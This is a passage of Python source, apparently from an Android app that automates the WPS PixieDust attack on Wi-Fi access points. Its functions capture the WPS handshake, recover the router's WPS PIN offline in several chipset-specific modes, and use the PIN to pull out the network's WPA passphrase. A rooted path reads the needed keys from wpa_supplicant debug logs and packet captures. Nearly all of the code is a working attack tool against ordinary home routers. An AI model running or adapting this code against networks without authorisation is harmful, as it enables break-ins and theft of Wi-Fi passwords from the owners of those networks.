            "modes_tried": list(outcome.modes_tried),
            "notes": list(outcome.notes),
            "error": None,
            "engine_error": False,
        }
    except BaseException as exc:
        tb = traceback.format_exc()
        logger.debug("PIXIE_CRACK: crack() failed: %s\n%s", exc, tb)
        return {
            "ok": False,
            "pin": None,
            "first_half": None,
            "mode": None,
            "engine": requested_engine,
            "seconds": 0.0,
            "notes": [],
            "error": str(exc),
            "traceback": tb,
            "engine_error": True,
        }


def verify(
    bssid: str,
    ssid: str,
    channel: int,
    pin: str,
    channel_source: str = "scan",
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """Exactly ONE live WPS attempt to verify a recovered PIN and obtain the PSK."""
    global _active_session
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {
                    "ok": False,
                    "attempted": False,
                    "pin_ok": False,
                    "pin": pin,
                    "psk": None,
                    "ssid": ssid,
                    "detail": "Adapter session not open",
                    "status_code": "session_not_open",
                    "config_error": None,
                    "config_error_name": "",
                    "error": "Adapter session not open",
                }
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                msg = f"Unknown or invalid channel ({channel}) for {bssid}; rescan or specify channel 1-14"
                return {
                    "ok": False,
                    "attempted": False,
                    "pin_ok": False,
                    "pin": pin,
                    "psk": None,
                    "ssid": ssid,
                    "detail": msg,
                    "status_code": "invalid_channel",
                    "config_error": None,
                    "config_error_name": "",
                    "error": msg,
                }

            logger.info(
                "PIXIE_SCAN: verify target bssid=%s channel=%d source=%s",
                bssid,
                channel,
                channel_source,
            )

            from pixie.live import AccessPoint

            target_ap = AccessPoint(
                bssid=bssid.lower(),
                ssid=ssid,
                channel=channel,
                wps=True,
            )

            ui = _BridgeUI(callback=on_log)
            ui.info(f"verify target {bssid} on channel {channel} (source: {channel_source})")
            res = _safe_run(_active_session.verify_pin(target_ap, pin=pin, ui=ui), timeout=40.0)
            psk = getattr(res, "psk", None)
            logs = _redact_secrets(ui.logs, pin=pin, psk=psk)

            return {
                "ok": bool(res.ok),
                "pin_ok": bool(getattr(res, "pin_ok", res.ok)),
                "pin": pin,
                "psk": psk,
                "ssid": getattr(res, "ssid", ssid),
                "detail": getattr(res, "detail", ""),
                "status_code": getattr(res, "status_code", "psk_ok" if res.ok else ""),
                "attempted": bool(getattr(res, "attempted", True)),
                "config_error": getattr(res, "config_error", None),
                "config_error_name": getattr(res, "config_error_name", ""),
                "flow": getattr(res, "flow", "verify_only"),
                "reached_m1": bool(getattr(res, "reached_m1", False)),
                "identity_reqs": int(getattr(res, "identity_reqs", 0)),
                "eapol_resends": int(getattr(res, "eapol_resends", 0)),
                "ack_failures": int(getattr(res, "ack_failures", 0)),
                "stage": getattr(res, "stage", "assoc"),
                "had_encrypted_settings": bool(getattr(res, "had_encrypted_settings", False)),
                "decrypt_ok": getattr(res, "decrypt_ok", None),
                "m4_sent": bool(getattr(res, "m4_sent", False)),
                "assoc_count": int(getattr(res, "assoc_count", 1)),
                "logs": logs,
                "error": None,
            }
        except BaseException as exc:
            return {
                "ok": False,
                "attempted": False,
                "pin_ok": False,
                "pin": pin,
                "psk": None,
                "ssid": ssid,
                "detail": str(exc),
                "status_code": "internal_error",
                "config_error": None,
                "config_error_name": "",
                "error": str(exc),
                "traceback": traceback.format_exc(),
            }


def auto_attack(
    bssid: str,
    ssid: str,
    channel: int,
    modes: Optional[Any] = None,
    deep: bool = False,
    engine: str = "native",
    timeout: float = 35.0,
    on_log: Optional[Callable[[str], None]] = None,
    channel_source: str = "scan",
    auto_verify: bool = True,
) -> Dict[str, Any]:
    """Automatic end-to-end PixieDust: capture M1-M3 -> offline PIN -> single M4-M7 PSK."""
    global _active_session
    requested_engine = (engine or "native").lower()
    ui = _BridgeUI(callback=on_log)
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {
                    "ok": False,
                    "pin_recovered": False,
                    "pin": None,
                    "status_code": "session_not_open",
                    "detail": "Adapter session not open",
                    "error": "Adapter session not open",
                    "engine_error": False,
                    "logs": ui.logs,
                }
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                msg = f"Unknown or invalid channel ({channel}) for {bssid}; rescan or specify channel 1-14"
                return {
                    "ok": False,
                    "pin_recovered": False,
                    "pin": None,
                    "status_code": "invalid_channel",
                    "detail": msg,
                    "error": msg,
                    "engine_error": False,
                    "logs": ui.logs,
                }

            import pixie.wpscrack as wpscrack
            from pixie.live import AccessPoint

            if (
                modes is None
                or (isinstance(modes, (list, tuple, set)) and len(modes) == 0)
                or (isinstance(modes, str) and not modes.strip())
            ):
                resolved_modes = wpscrack.resolve_modes(None, deep=bool(deep))
            elif isinstance(modes, str):
                resolved_modes = wpscrack.resolve_modes(modes, deep=bool(deep))
            else:
                mode_str = ",".join(str(m).strip() for m in modes)
                resolved_modes = wpscrack.resolve_modes(mode_str, deep=bool(deep))

            logger.info(
                "PIXIE_SCAN: auto_attack target bssid=%s channel=%d source=%s auto_verify=%s",
                bssid,
                channel,
                channel_source,
                bool(auto_verify),
            )
            ui.info(f"auto_attack target {bssid} on channel {channel} (source: {channel_source})")

            target_ap = AccessPoint(
                bssid=bssid.lower(),
                ssid=ssid,
                channel=channel,
                wps=True,
            )

            coro_timeout = max(95.0, float(timeout) + 60.0) if auto_verify else max(25.0, float(timeout) + 20.0)
            res = _safe_run(
                _active_session.auto_pin_to_psk(
                    target_ap,
                    modes=resolved_modes,
                    deep=bool(deep),
                    engine=requested_engine,
                    auto_verify=bool(auto_verify),
                    capture_timeout=float(timeout),
                    ui=ui,
                ),
                timeout=coro_timeout,
            )

            crack = dict(res.crack or {})
            verify_res = res.verify
            psk = getattr(verify_res, "psk", None)
            cap_vals = res.capture.values() if res.capture is not None else None
            cap_notes = list(res.capture.notes) if res.capture is not None else []
            pin_val = crack.get("pin")
            if pin_val is not None:
                pin_val = str(pin_val)
            logs = _redact_secrets(ui.logs, pin=pin_val, psk=psk)

            verify_dict = {
                "attempted": bool(verify_res.attempted),
                "ok": bool(verify_res.ok),
                "pin_ok": bool(getattr(verify_res, "pin_ok", verify_res.ok)),
                "pin": str(verify_res.pin or pin_val or ""),
                "psk": psk,
                "ssid": verify_res.ssid or ssid,
                "detail": verify_res.detail,
                "status_code": verify_res.status_code or res.status_code,
                "config_error": verify_res.config_error,
                "config_error_name": getattr(verify_res, "config_error_name", ""),
                "flow": verify_res.flow,
                "reached_m1": bool(verify_res.reached_m1),
                "identity_reqs": int(verify_res.identity_reqs),
                "eapol_resends": int(verify_res.eapol_resends),
                "ack_failures": int(verify_res.ack_failures),
                "stage": verify_res.stage,
                "had_encrypted_settings": bool(verify_res.had_encrypted_settings),
                "decrypt_ok": verify_res.decrypt_ok,
                "m4_sent": bool(verify_res.m4_sent),
                "assoc_count": int(verify_res.assoc_count),
            }

            return {
                "ok": bool(verify_res.ok) if auto_verify else bool(res.pin_recovered),
                "pin_recovered": bool(res.pin_recovered),
                "pin": pin_val,
                "first_half": crack.get("first_half"),
                "mode": crack.get("mode"),
                "engine": crack.get("engine", requested_engine),
                "seconds": round(float(crack.get("seconds", 0.0) or 0.0), 3),
                "modes_tried": list(crack.get("modes_tried") or resolved_modes),
                "notes": list(crack.get("notes") or []),
                "engine_error": False,
                "capture": cap_vals,
                "capture_notes": cap_notes,
                "verify": verify_dict,
                "status_code": res.status_code,
                "flow": res.flow,
                "assoc_count": int(res.assoc_count),
                "detail": res.detail,
                "logs": logs,
                "error": None,
            }
        except BaseException as exc:
            tb = traceback.format_exc()
            logger.error("PIXIE_SCAN: auto_attack() exception: %s\n%s", exc, tb)
            msg = str(exc)
            lower = msg.lower()
            status = "internal_error"
            if "no m1" in lower or "no reply to m1" in lower:
                status = "no_m1"
            elif "locked" in lower:
                status = "locked"
            elif "association" in lower:
                status = "assoc_failed"
            elif "timeout" in lower:
                status = "timeout"
            return {
                "ok": False,
                "pin_recovered": False,
                "pin": None,
                "first_half": None,
                "mode": None,
                "engine": requested_engine,
                "seconds": 0.0,
                "modes_tried": [],
                "notes": [],
                "engine_error": False,
                "capture": None,
                "capture_notes": [],
                "verify": {
                    "attempted": False,
                    "ok": False,
                    "pin_ok": False,
                    "pin": "",
                    "psk": None,
                    "ssid": ssid,
                    "detail": msg,
                    "status_code": status,
                    "config_error": None,
                    "config_error_name": "",
                    "flow": "none",
                    "reached_m1": False,
                    "identity_reqs": 0,
                    "eapol_resends": 0,
                    "ack_failures": 0,
                    "stage": "assoc",
                    "had_encrypted_settings": False,
                    "decrypt_ok": None,
                    "m4_sent": False,
                    "assoc_count": 0,
                },
                "status_code": status,
                "flow": "none",
                "assoc_count": 0,
                "detail": msg,
                "logs": ui.logs,
                "error": msg,
                "traceback": tb,
            }


async def _passive_rx_probe(iface, channel: int = 6, duration_s: float = 1.2) -> Dict[str, int]:
    """Tunes passively to one channel without TX and counts RX bursts, packets, and beacons."""
    from wifit3.dot11.packet import BeaconPacket

    counts = {"rx_bursts": 0, "raw_packets": 0, "beacons": 0}

    def _on_pkt(pkt):
        counts["raw_packets"] += 1
        if isinstance(pkt, BeaconPacket):
            counts["beacons"] += 1

    reader = getattr(getattr(iface, "driver", None), "_reader", None)
    bursts_before = int(getattr(reader, "_bufs_consumed", 0) or 0) if reader else 0
    iface.register_rx_callback(_on_pkt)
    try:
        await iface.set_channel(channel, scan=True)
        await asyncio.sleep(max(0.2, duration_s))
    finally:
        iface.unregister_rx_callback(_on_pkt)
        bursts_after = int(getattr(reader, "_bufs_consumed", 0) or 0) if reader else 0
        counts["rx_bursts"] = max(0, bursts_after - bursts_before)
    return counts


def test_driver(
    fd: int,
    vid: int,
    pid: int,
    native_lib_dir: str,
    override: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    """Dry-run driver bringup + passive RX check (no TX) and clean teardown."""
    steps: List[Dict[str, Any]] = []
    iface = None
    with _OP_LOCK:
        _close_active_unlocked()
        try:
            from . import libusb_fd
            import pixie.thirdparty as thirdparty

            thirdparty.ensure_importable()

            # Step 1: Wrap USB FD
            try:
                libusb_fd.install_fd_backend(fd, vid, pid, native_lib_dir)
                steps.append({"name": "Wrap USB file descriptor", "ok": True, "detail": f"FD {fd} wrapped"})
            except Exception as e:
                steps.append({"name": "Wrap USB file descriptor", "ok": False, "detail": str(e)})
                return {"ok": False, "steps": steps, "error": str(e)}

            # Step 2: Identify Chipset & Driver
            from wifit3.device import manager

            try:
                claims = manager.supported_ids()
                claim = claims.get((vid, pid))
                chip_name = claim.key if claim else f"0x{vid:04x}:0x{pid:04x}"
                if override and override.get("chipset"):
                    chip_name = override["chipset"]
                steps.append({"name": "Match driver for VID:PID", "ok": True, "detail": f"Chipset: {chip_name}"})
            except Exception as e:
                steps.append({"name": "Match driver for VID:PID", "ok": False, "detail": str(e)})
                return {"ok": False, "steps": steps, "error": str(e)}

            # Step 3: Bring up Interface
            try:
                ifaces = manager.wlan_ifaces()
                if not ifaces:
                    raise RuntimeError("No WLAN interfaces enumerated")
                iface = ifaces[0]
                ok = _safe_run(iface.connect(), timeout=20.0)
                if not ok:
                    raise RuntimeError("iface.connect() returned False")
                steps.append({"name": "Initialize chip & EEPROM", "ok": True, "detail": f"Connected {iface.name}"})
            except Exception as e:
                steps.append({"name": "Initialize chip & EEPROM", "ok": False, "detail": str(e)})
                return {"ok": False, "steps": steps, "error": str(e)}

            # Step 4: Channel Switch Test (1 -> 6 -> 11)
            try:
                for ch in (1, 6, 11):
                    _safe_run(iface.set_channel(ch, scan=True), timeout=5.0)
                steps.append({"name": "Channel hop (1 -> 6 -> 11)", "ok": True, "detail": "Radio PLL tuned successfully"})
            except Exception as e:
                steps.append({"name": "Channel hop (1 -> 6 -> 11)", "ok": False, "detail": str(e)})

            # Step 5: Passive RX diagnostic on CH 6 (zero packets transmitted)
            try:
                rx_stats = _safe_run(_passive_rx_probe(iface, channel=6, duration_s=1.2), timeout=5.0)
                steps.append({
                    "name": "Passive RX frames (CH 6, no TX)",
                    "ok": True,
                    "detail": (
                        f"bursts={rx_stats['rx_bursts']}, "
                        f"frames={rx_stats['raw_packets']}, "
                        f"beacons={rx_stats['beacons']}"
                    ),
                })
            except Exception as e:
                steps.append({"name": "Passive RX frames (CH 6, no TX)", "ok": False, "detail": str(e)})

            # Step 6: Clean Release
            try:
                _safe_run(iface.close(), timeout=5.0)
                iface = None
                libusb_fd.close_fd()
                steps.append({"name": "Release USB interface", "ok": True, "detail": "Interface detached cleanly"})
            except Exception as e:
                steps.append({"name": "Release USB interface", "ok": False, "detail": str(e)})

            all_ok = all(s["ok"] for s in steps)
            return {"ok": all_ok, "steps": steps, "error": None if all_ok else "One or more steps failed"}

        except BaseException as exc:
            return {"ok": False, "steps": steps, "error": str(exc), "traceback": traceback.format_exc()}
        finally:
            if iface is not None:
                try:
                    _safe_run(iface.close(), timeout=5.0)
                except Exception:
                    pass
            try:
                from . import libusb_fd
                libusb_fd.close_fd()
            except Exception:
                pass


# ---------------------------------------------------------------- root PixieDust
#
# The phone's own radio cannot enter monitor mode, but it CAN act as the WPS
# registrar through Android's ``wpa_supplicant``.  With ``wps_reg <bssid> <pin>``
# the AP (the enrollee) sends M1 and M3; a private ``wpa_supplicant`` started
# with ``-ddd -K`` logs the AuthKey and a concurrent ``tcpdump`` keeps the full
# 192-byte DH public keys (logcat truncates hexdumps longer than 32 bytes).
# ``recover_pin`` then solves the PIN offline, exactly like an adapter capture.

_ROOT_WSC_MESSAGES = {0x04: "M1", 0x05: "M2", 0x07: "M3"}
_ROOT_SNAP_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"


def _root_iter_pcap(data: bytes):
    import struct as _struct

    if len(data) < 24:
        return
    magic = data[:4]
    if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
        endian = "<"
    elif magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        endian = ">"
    else:
        return
    linktype = _struct.unpack(endian + "I", data[20:24])[0] & 0x0FFFFFFF
    off = 24
    while off + 16 <= len(data):
        incl = _struct.unpack(endian + "I", data[off + 8:off + 12])[0]
        off += 16
        chunk = data[off:off + incl]
        off += incl
        if not chunk:
            return
        yield linktype, chunk


def _root_tlvs(blob: bytes) -> Dict[int, bytes]:
    import struct as _struct

    attrs: Dict[int, bytes] = {}
    off = 0
    while off + 4 <= len(blob):
        aid, alen = _struct.unpack(">HH", blob[off:off + 4])
        off += 4
        value = blob[off:off + alen]
        off += alen
        if aid not in attrs:
            attrs[aid] = value
    return attrs


def _root_eap_wsc(eapol: bytes):
    """EAPOL -> EAP -> WFA expanded -> WSC TLVs."""
    import struct as _struct

    if len(eapol) < 5 or eapol[1] != 0:
        return None
    eapol_len = _struct.unpack(">H", eapol[2:4])[0]
    eap = eapol[4:4 + eapol_len]
    if len(eap) < 9 or eap[4] != 254:
        return None
    eap_len = _struct.unpack(">H", eap[2:4])[0]
    end = eap_len if 5 <= eap_len <= len(eap) else len(eap)
    body = eap[5:end]
    if len(body) < 9:
        return None
    if body[0:3] != b"\x00\x37\x2a" or body[3:7] != b"\x00\x00\x00\x01":
        return None
    return _root_tlvs(body[9:])


def _root_80211_eapol(frame: bytes):
    if len(frame) < 24:
        return None
    fc0, fc1 = frame[0], frame[1]
    subtype = (fc0 >> 4) & 0x0F
    header = 30 if (fc1 & 0x03) == 0x03 else 24
    if subtype & 0x08:  # QoS data
        header += 2
    idx = frame.find(_ROOT_SNAP_EAPOL, header, min(len(frame), header + 64))
    if idx < 0:
        return None
    return frame[idx + len(_ROOT_SNAP_EAPOL):]


# OneShot parity: the debug log of ``wpa_supplicant -dd -K`` carries every WSC
# field as a hexdump.  On Android that log is logcat, which clips long lines, so
# a field is accepted only when the bytes that survived match the declared
# length; the pcap is still the authority for the 192-byte DH keys.
_OS_FIELD_KEYS = {
    "Enrollee Nonce": "e_nonce",
    "DH peer Public Key": "pke",
    "DH own Public Key": "pkr",
    "AuthKey": "authkey",
    "E-Hash1": "e_hash1",
    "E-Hash2": "e_hash2",
    "Network Key": "netkey",
}
_OS_FIELD_BYTES = {
    "e_nonce": 16, "pke": 192, "pkr": 192,
    "authkey": 32, "e_hash1": 32, "e_hash2": 32,
}
_OS_FIELD_RX = None


def _root_log_fields(log_text: str) -> Dict[str, bytes]:
    """WPS fields from a ``wpa_supplicant`` debug log (OneShot's parser)."""
    import re as _re

    global _OS_FIELD_RX
    if _OS_FIELD_RX is None:
        _OS_FIELD_RX = _re.compile(
            r"(Enrollee Nonce|DH peer Public Key|DH own Public Key|AuthKey"
            r"|E-Hash1|E-Hash2|Network Key) - hexdump\(len=(\d+)\):"
            r"((?:[ \t]*[0-9A-Fa-f]{2})+)"
        )
    fields: Dict[str, bytes] = {}
    for match in _OS_FIELD_RX.finditer(log_text or ""):
        title, declared, chunk = match.group(1), int(match.group(2)), match.group(3)
        key = _OS_FIELD_KEYS[title]
        if key in fields:
            continue
        raw = bytes.fromhex(_re.sub(r"[ \t]+", "", chunk))
        if key == "netkey":
            # Any length is fine, but a clipped line is not a network key.
            if raw and len(raw) == declared:
                fields[key] = raw
            continue
        if len(raw) != declared or declared != _OS_FIELD_BYTES[key]:
            continue
        fields[key] = raw
    return fields


def _root_pcap_messages(path: str, bssid: str = "") -> Dict[str, Dict[int, bytes]]:
    import struct as _struct

    if not path or not os.path.exists(path) or os.path.getsize(path) <= 24:
        return {}
    with open(path, "rb") as handle:
        data = handle.read()
    found: Dict[str, Dict[int, bytes]] = {}
    want = (bssid or "").replace("-", ":").lower()
    for linktype, packet in _root_iter_pcap(data):
        src = dst = b""
        eapol = None
        if linktype == 1:  # Ethernet (tcpdump on wlan0 in managed mode)
            if len(packet) < 14 or _struct.unpack(">H", packet[12:14])[0] != 0x888E:
                continue
            dst, src = packet[0:6], packet[6:12]
            eapol = packet[14:]
        elif linktype == 127:  # radiotap
            if len(packet) < 4:
                continue
            radiotap_len = _struct.unpack("<H", packet[2:4])[0]
            frame = packet[radiotap_len:] if 4 <= radiotap_len <= len(packet) else packet
            if len(frame) >= 22:
                dst, src = frame[4:10], frame[10:16]
            eapol = _root_80211_eapol(frame)
        elif linktype in (105, 0):  # raw 802.11
            if len(packet) >= 22:
                dst, src = packet[4:10], packet[10:16]
            eapol = _root_80211_eapol(packet)
        if eapol is None:
            continue
        attrs = _root_eap_wsc(eapol)
        if not attrs:
            continue
        raw_type = attrs.get(0x1022)
        if not raw_type:
            continue
        name = _ROOT_WSC_MESSAGES.get(raw_type[0])
        if not name or name in found:
            continue
        if want:
            src_s = ":".join(f"{b:02x}" for b in src)
            dst_s = ":".join(f"{b:02x}" for b in dst)
            if name in ("M1", "M3") and src_s != want:
                continue
            if name == "M2" and dst_s != want:
                continue
        found[name] = attrs
    return found


def _root_authkey(log_text: str) -> bytes:
    return _root_log_fields(log_text).get("authkey", b"")


_ROOT_CACHE: Dict[tuple, tuple] = {}


def _root_stamp(path: str):
    """(size, mtime) so a cached parse is reused only while the file is unchanged."""
    try:
        st = os.stat(path)
        return (st.st_size, st.st_mtime_ns)
    except OSError:
        return (0, 0)


def _root_sources(pcap_path: str, log_path: str = "", bssid: str = ""):
    """Merge the pcap and the supplicant log into one set of WSC fields.

    The transcript reads the same two files twice (``root_fields`` for the
    ``[P]`` lines, then ``root_recover`` for the PIN), so the parse is memoised
    per unchanged file pair: on the phone the second pass cost a visible pause.
    """
    key = (pcap_path, log_path, bssid, _root_stamp(pcap_path),
           _root_stamp(log_path) if log_path else (0, 0))
    cached = _ROOT_CACHE.get(key)
    if cached is not None:
        return cached
    log_text = ""
    if log_path and os.path.exists(log_path):
        with open(log_path, "r", encoding="utf-8", errors="replace") as handle:
            log_text = handle.read()
    from_log = _root_log_fields(log_text)

    messages = _root_pcap_messages(pcap_path, bssid)
    m1 = messages.get("M1", {})
    m2 = messages.get("M2", {})
    m3 = messages.get("M3", {})
    fields = {
        "pke": m1.get(0x1032, b"") or from_log.get("pke", b""),
        "e_nonce": m1.get(0x101A, b"") or from_log.get("e_nonce", b""),
        "enrollee_mac": m1.get(0x1020, b""),
        "pkr": m2.get(0x1032, b"") or from_log.get("pkr", b""),
        "e_hash1": m3.get(0x1014, b"") or from_log.get("e_hash1", b""),
        "e_hash2": m3.get(0x1015, b"") or from_log.get("e_hash2", b""),
        "authkey": from_log.get("authkey", b""),
        "netkey": from_log.get("netkey", b""),
    }
    sizes = [
        ("M1 DH key", "pke", 192),
        ("M1 nonce", "e_nonce", 16),
        ("M2 DH key", "pkr", 192),
        ("M3 E-Hash1", "e_hash1", 32),
        ("M3 E-Hash2", "e_hash2", 32),
        ("AuthKey", "authkey", 32),
    ]
    missing = [name for name, key, size in sizes if len(fields[key]) != size]
    if len(_ROOT_CACHE) > 4:
        _ROOT_CACHE.clear()
    _ROOT_CACHE[key] = (fields, missing, sorted(messages))
    return fields, missing, sorted(messages)


def _rtl_nonce_candidate(nonce: bytes) -> bool:
    """Whether a nonce has the shape glibc's 31-bit ``random()`` produces.

    Pixiewps uses the same test before spending time on the RTL819x timestamp
    sweep.  A random 16-byte nonce passes only one time in sixteen, so the
    automatic search costs little on APs that cannot be RTL819x.
    """
    return len(nonce) == 16 and not any(nonce[i] & 0x80 for i in (0, 4, 8, 12))


def root_prepare() -> bool:
    """Warm the offline-recovery import while the shell exchange is still running.

    The first ``root_recover`` used to pay the import of the whole recovery
    stack; started up front, that work overlaps the capture and the terminal
    does not stall between the capture and the PIN search.
    """
    try:
        _root_log_fields("")  # compiles the field regex once
        from wifit3.campaigns.wps import pixie_native
        from wifit3.campaigns.wps.pixie import PixieBundle, PixieMode, recover_pin  # noqa: F401
        pixie_native.available()  # dlopen the bundled pixiewps before it is needed
        return True
    except BaseException as exc:
        logger.error("PIXIE_SCAN: root_prepare() failed: %s", exc)
        return False


def root_fields(pcap_path: str, log_path: str = "", bssid: str = "") -> Dict[str, Any]:
    """The six WSC values, for the OneShot-style ``[P]`` transcript lines."""
    empty = {"ok": False, "error": "", "pke": "", "pkr": "", "e_nonce": "",
             "e_hash1": "", "e_hash2": "", "authkey": ""}
    try:
        fields, missing, _seen = _root_sources(pcap_path, log_path, bssid)
        out = {key: fields[key].hex() for key in
               ("pke", "pkr", "e_nonce", "e_hash1", "e_hash2", "authkey")}
        if missing:
            return {**empty, **out, "error": "capture incomplete: missing " + ", ".join(missing)}
        return {**empty, **out, "ok": True}
    except BaseException as exc:
        logger.error("PIXIE_SCAN: root_fields() failed: %s", exc)
        return {**empty, "error": str(exc)}


def root_recover(pcap_path: str, log_path: str = "", bssid: str = "",
                 deep: bool = False) -> Dict[str, Any]:
    """Offline PixieDust recovery from a rooted ``wpa_supplicant`` exchange.

    Mirrors kimocoder's OneShot: the WSC fields are read from the supplicant's
    ``-dd -K`` debug log when a field is complete, and from the pcap otherwise
    (the pcap is authoritative for the 192-byte DH keys on Android, where the
    log is logcat and clips long hexdumps).  A ``Network Key`` seen in the log
    is returned as ``psk`` so a successful exchange never needs a second one.
    """
    started = time.time()
    empty: Dict[str, Any] = {
        "ok": False, "error": "", "pin": "", "mode": "", "seconds": 0.0,
        "notes": [], "pke": "", "pkr": "", "e_nonce": "", "e_hash1": "",
        "e_hash2": "", "authkey": "", "enrollee_mac": bssid or "", "psk": "",
    }
    try:
        fields, missing, seen = _root_sources(pcap_path, log_path, bssid)
        pke = fields["pke"]
        pkr = fields["pkr"]
        e_nonce = fields["e_nonce"]
        mac_e = fields["enrollee_mac"]
        e_hash1 = fields["e_hash1"]
        e_hash2 = fields["e_hash2"]
        authkey = fields["authkey"]
        if missing:
            return {
                **empty,
                "error": "capture incomplete: missing " + ", ".join(missing)
                         + " (pcap held " + (", ".join(seen) or "nothing") + ")",
            }

        from wifit3.campaigns.wps import pixie_native
        from wifit3.campaigns.wps.pixie import PixieBundle, PixieMode, recover_pin

        bundle = PixieBundle(
            pke=pke,
            pkr=pkr,
            e_hash1=e_hash1,
            e_hash2=e_hash2,
            e_nonce=e_nonce,
            authkey=authkey,
            enrollee_mac=mac_e if len(mac_e) == 6 else None,
        )
        labels = {
            PixieMode.NULL_SECRET: "null",
            PixieMode.STATIC_SECRET: "static",
            PixieMode.RALINK: "ralink",
            PixieMode.RTL819X: "rtl819x",
            PixieMode.ECOS_SIMPLE: "ecos",
        }
        # Ralink/MediaTek is by far the common case for the rooted supplicant
        # captures this app makes, and it fails in microseconds on other chips;
        # trying it first skips the two full 10,000-value sweeps (~4 s here).
        modes = [PixieMode.RALINK, PixieMode.NULL_SECRET, PixieMode.STATIC_SECRET]
        # OneShot's pixiewps runs the RTL819x timestamp search automatically.
        # Doing the same here is what turns "PIN not found" into a hit on
        # Realtek-based APs.  The bundled C library makes that search cost the
        # same few seconds as OneShot, so it is always worth trying when the
        # native library is present; the pure-Python sweep still needs the
        # glibc nonce shape (or the deep setting) to avoid a minute of work.
        native = pixie_native.available()
        if native or deep or _rtl_nonce_candidate(e_nonce):
            modes.append(PixieMode.RTL819X)
        if native:
            # pixiewps' auto sequence ends with the eCos seed sweep.  It is
            # only cheap in C (~0.2 s), so keep the Python path as it was.
            modes.append(PixieMode.ECOS_SIMPLE)
        notes: List[str] = []
        pin = ""
        mode = ""
        # One call with every mode reuses the same 10,000-entry PSK cache.
        outcome = recover_pin(bundle, modes=modes, deep=deep)
        if outcome.pin is not None:
            pin = str(outcome.pin)
            mode = labels[outcome.mode]
        elif outcome.first_half is not None:
            notes.append(
                f"first half {outcome.first_half} proven by {labels[outcome.mode]}"
            )

        capture = {
            "pke": pke.hex(),
            "pkr": pkr.hex(),
            "e_nonce": e_nonce.hex(),
            "e_hash1": e_hash1.hex(),
            "e_hash2": e_hash2.hex(),
            "authkey": authkey.hex(),
            "enrollee_mac": ":".join(f"{b:02x}" for b in mac_e) if len(mac_e) == 6 else "",
        }

        psk = ""
        netkey = fields["netkey"]
        if netkey:
            try:
                candidate = netkey.decode("utf-8")
                if candidate.isprintable() and "\x00" not in candidate:
                    psk = candidate
            except UnicodeDecodeError:
                psk = ""

        if not pin:
            return {
                **empty, **capture, "notes": notes, "psk": psk,
                "seconds": round(time.time() - started, 3),
                "error": "PIN not found in this exchange",
            }
        return {
            **empty, **capture, "ok": True, "pin": pin, "mode": mode,
            "notes": notes, "psk": psk, "seconds": round(time.time() - started, 3),
        }
    except BaseException as exc:
        logger.error("PIXIE_SCAN: root_recover() failed: %s\n%s", exc, traceback.format_exc())
        return {**empty, "error": str(exc), "traceback": traceback.format_exc()}
